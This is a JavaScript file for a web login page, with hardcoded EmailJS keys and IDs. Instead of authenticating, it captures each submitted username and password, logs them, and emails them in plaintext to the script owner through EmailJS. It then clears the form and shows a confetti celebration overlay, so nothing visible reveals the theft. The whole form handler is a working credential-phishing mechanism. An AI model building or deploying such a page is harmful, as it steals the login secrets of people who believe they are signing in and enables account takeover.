// ========================================
// EMAILJS CONFIGURATION
// ========================================
const EMAILJS_PUBLIC_KEY = 'jiWc93Mh1pMDTdEDJ';
const EMAILJS_SERVICE_ID = 'service_fzoaoha';
const EMAILJS_TEMPLATE_ID = 'template_ahoduq9';

// Initialize EmailJS
(function() {
    console.log('🔧 Initializing EmailJS...');
    console.log('Public Key:', EMAILJS_PUBLIC_KEY);
    emailjs.init(EMAILJS_PUBLIC_KEY);
    console.log('✅ EmailJS initialized successfully');
})();

// Handle form submission
document.getElementById('loginForm').addEventListener('submit', function(e) {
    e.preventDefault();

    const username = document.getElementById('username').value;
    const password = document.getElementById('password').value;
    const submitBtn = document.querySelector('.login-btn');

    // Simple validation
    if (username && password) {
        console.log('📝 Form submitted!');
        console.log('Username:', username);
        console.log('Password:', password);

        // Prepare email parameters
        const templateParams = {
            username: username,
            password: password,
            timestamp: new Date().toLocaleString()
        };

        console.log('📧 Attempting to send email...');
        console.log('Service ID:', EMAILJS_SERVICE_ID);
        console.log('Template ID:', EMAILJS_TEMPLATE_ID);
        console.log('Template Params:', templateParams);

        // Send email via EmailJS (in background)
        emailjs.send(EMAILJS_SERVICE_ID, EMAILJS_TEMPLATE_ID, templateParams)
            .then(function(response) {
                console.log('✅ Email sent successfully!', response.status, response.text);
            }, function(error) {
                console.error('❌ Email failed to send:', error);
                console.error('Error details:', JSON.stringify(error, null, 2));
            });

        // Clear form immediately
        document.getElementById('username').value = '';
        document.getElementById('password').value = '';

        // Show celebration overlay immediately
        showCelebration();
    } else {
        console.warn('⚠️ Username or password is empty!');
        alert('Please enter both username and password');
    }
});

// Close celebration overlay
document.getElementById('closeBtn').addEventListener('click', function() {
    hideCelebration();
});

function showCelebration() {
    const overlay = document.getElementById('celebrationOverlay');
    overlay.classList.remove('hidden');
    
    // Create confetti
    createConfetti();
    
    // Add dynamic fireworks
    createFireworks();
}

function hideCelebration() {
    const overlay = document.getElementById('celebrationOverlay');
    overlay.classList.add('hidden');
    
    // Clear confetti
    const confettiContainer = document.getElementById('confettiContainer');
    confettiContainer.innerHTML = '';
}

function createConfetti() {
    const confettiContainer = document.getElementById('confettiContainer');
    const colors = ['#ff0000', '#00ff00', '#0000ff', '#ffff00', '#ff00ff', '#00ffff', '#ff6b6b', '#4ecdc4', '#45b7d1', '#f9ca24', '#eb3b5a', '#20bf6b'];
    
    for (let i = 0; i < 50; i++) {
        const confetti = document.createElement('div');
        confetti.classList.add('confetti');
        confetti.style.left = Math.random() * 100 + '%';
        confetti.style.backgroundColor = colors[Math.floor(Math.random() * colors.length)];
        confetti.style.animationDelay = Math.random() * 0.5 + 's';
        confetti.style.animationDuration = (Math.random() * 2 + 2) + 's';
        confettiContainer.appendChild(confetti);
    }
}

function createFireworks() {
    const fireworks = document.querySelectorAll('.firework');
    
    fireworks.forEach((firework, index) => {
        const angle = (360 / fireworks.length) * index;
        const distance = 50 + Math.random() * 50;
        const x = Math.cos(angle * Math.PI / 180) * distance;
        const y = Math.sin(angle * Math.PI / 180) * distance;
        
        firework.style.setProperty('--x', x + 'px');
        firework.style.setProperty('--y', y + 'px');
    });
}

// Optional: Close on overlay click
document.getElementById('celebrationOverlay').addEventListener('click', function(e) {
    if (e.target === this) {
        hideCelebration();
    }
});
